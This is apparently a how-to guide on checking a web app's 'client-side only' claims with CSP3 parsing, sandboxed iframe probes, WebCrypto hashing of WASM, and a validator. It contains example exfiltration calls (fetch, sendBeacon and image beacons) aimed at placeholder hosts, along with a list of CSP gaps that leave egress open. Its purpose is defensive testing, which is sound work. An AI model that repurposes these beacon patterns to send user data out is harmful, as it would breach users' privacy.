---
title: How to Verify a Web App's 'Zero-Upload / 100% Client-Side' Claims (CSP3 Probes,
  WebCrypto Hashing, WASM Checks)
diataxis: How-to Guide
domain: security-privacy
topic: web-security
source: DEV.to Tech News
source_url: https://dev.to/utilvo/how-to-test-whether-a-web-app-actually-obeys-zero-upload-claims-using-csp3-webcrypto--2pgo
date: '2026-12-07'
keywords:
- knowledge-base
- web-security
- security-privacy
- how-to
---
# How to Verify a Web App's "Zero-Upload / 100% Client-Side" Claims

A "100% client-side — your files never leave your browser" badge on a WebAssembly/Web Worker tool (PDF, image, financial-file processors) is unfalsifiable **unless you can machine-audit it per release**. An HTTP response header alone never proves it: an adversarial or misconfigured server can emit any header while still uploading bytes. The draft IETF header `Client-Only-Processing` (individual Internet-Draft `draft-ayoub-http-client-only-processing`, encoded with RFC 9651 structured-field dictionary syntax) is deliberately only a **falsifiable contract** — the verification happens when an auditor cross-checks the declaration against three executable layers.

```
Client-Only-Processing: mode=strict, egress=none, sri=?1, isolated=?1,
  manifest="/.well-known/client-only-processing.json", v=1
Content-Security-Policy: default-src 'self'; connect-src 'none';
  img-src 'self' data: blob:; style-src 'self' 'unsafe-inline';
  media-src 'self' blob:; form-action 'none';
  frame-src 'none'; object-src 'none'; base-uri 'none'
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Embedder-Policy: require-corp
Cache-Control: public, max-age=300, must-revalidate
```

Note: RFC 9651 standardizes only the *wire syntax* (dictionaries, tokens, `?1`/`?0` booleans), not the header semantics.

## Layer 1 — Parse CSP3 directives for the fallback traps

Checking only `connect-src 'none'` is not enough:

1. `default-src` does **not** fall back to `form-action` or `base-uri` — omitting `form-action 'none'` leaves `<form action="https://collector.example">` fully open.
2. `img-src https:` still allows query-string beacons (`new Image().src = "https://collector.example/px?d=..."`) even with `fetch`/XHR locked down.
3. Dedicated/Shared Web Workers fetched over HTTPS enforce **their own response CSP headers**, they do not inherit the document CSP.

Fail `mode=strict` whenever `connect-src`, `form-action`, `img-src`, `media-src`, `frame-src`, or `object-src` contradicts `egress=none`.

## Layer 2 — Live CSP probes in a sandboxed iframe (what the engine actually blocks)

Static parsing tells you what the header *says*; spawn `<iframe sandbox="allow-scripts">` with a `<meta http-equiv="Content-Security-Policy">` and count real `SecurityPolicyViolationEvent` callbacks while firing exfiltration attempts at an RFC 2606 `.invalid` host:

```js
document.addEventListener('securitypolicyviolation', (e) => {
  violations.push({
    effectiveDirective: e.effectiveDirective,
    blockedURI: e.blockedURI,
    disposition: e.disposition,
  });
});
fetch('https://csp-probe.invalid/exfil-fetch', { method: 'POST', mode: 'no-cors', body: 'probe' }).catch(() => {});
if (navigator.sendBeacon) navigator.sendBeacon('https://csp-probe.invalid/exfil-beacon', 'probe');
const imgDone = new Promise((resolve) => {
  const img = new Image(); img.onload = img.onerror = resolve;
  img.src = 'https://csp-probe.invalid/exfil-img.gif?d=probe';
});
```

**Chromium gotcha:** `sandbox="allow-scripts"` without `allow-same-origin` makes the iframe an opaque-origin, cross-origin frame. Hidden via `display:none` or `left:-9999px`, Chromium applies **off-screen cross-origin timer throttling** and stalls `setTimeout()` inside the probe. Keep the 1×1 iframe *inside the viewport* (`position:fixed; bottom:0; right:0; width:1px; height:1px; opacity:0; pointer-events:none`) and the probe settles in &lt;200 ms.

**Be honest about coverage:** a `<meta>` CSP probe cannot prove `WebRTC ICE/STUN` hostname lookups are blocked (`RTCPeerConnection` is not reliably gated by `connect-src`) nor top-level navigations (`window.location` — `navigate-to` was dropped from CSP3).

## Layer 3 — WebCrypto hash + real `WebAssembly.instantiate()`

Manifest integrity must use real digests over real binaries:

```js
const digestBuffer = await crypto.subtle.digest('SHA-256', wasmBytes);
const computedBase64 = btoa(String.fromCharCode(...new Uint8Array(digestBuffer)));
const { instance } = await WebAssembly.instantiate(wasmBytes);
console.log(instance.exports.is_pdf_magic(0x25504446)); // 1 (%PDF matched)
console.log(instance.exports.is_pdf_magic(0x504b0304)); // 0 (ZIP rejected)
```

Flipping a single bit in `wasmBytes` changes the SHA-256 and trips `HASH_MISMATCH` even if every header looks compliant.

## Run the reference validator

Zero-dependency Node.js 18+ (no `npm install`), 8 positive/negative vectors:

```bash
git clone https://github.com/utilvo/client-only-processing-validator.git
cd client-only-processing-validator
node test-cases/run-tests.mjs                                   # all 8 checks incl. live WASM instantiation
node validator/validate.mjs examples/valid-strict-response.json # compliant strict response → exit 0
node validator/validate.mjs examples/fail-empty-sha256-manifest.json  # empty-input SHA-256 placeholder bug → exit 1
```

## Three-layer verification model (diagram)

![Zero-upload verification: declared header contract cross-checked against CSP3 parsing, live iframe probes, and WASM hash checks](zero-upload-three-layer-verification.svg)

## References

- **DEV.to walkthrough (CSP3, WebCrypto & WebAssembly):** [https://dev.to/utilvo/how-to-test-whether-a-web-app-actually-obeys-zero-upload-claims-using-csp3-webcrypto--2pgo](https://dev.to/utilvo/how-to-test-whether-a-web-app-actually-obeys-zero-upload-claims-using-csp3-webcrypto--2pgo)
- **IETF Internet-Draft:** [https://datatracker.ietf.org/doc/draft-ayoub-http-client-only-processing/](https://datatracker.ietf.org/doc/draft-ayoub-http-client-only-processing/)
- **Reference validator (GitHub):** [https://github.com/utilvo/client-only-processing-validator](https://github.com/utilvo/client-only-processing-validator)
- **Research monograph (Utilvo):** [https://utilvo.com/research/verifiable-client-side-processing](https://utilvo.com/research/verifiable-client-side-processing)
- Related in KB: [[howto-adaptive-waf-hardening-co-evolving-llm-agents]]
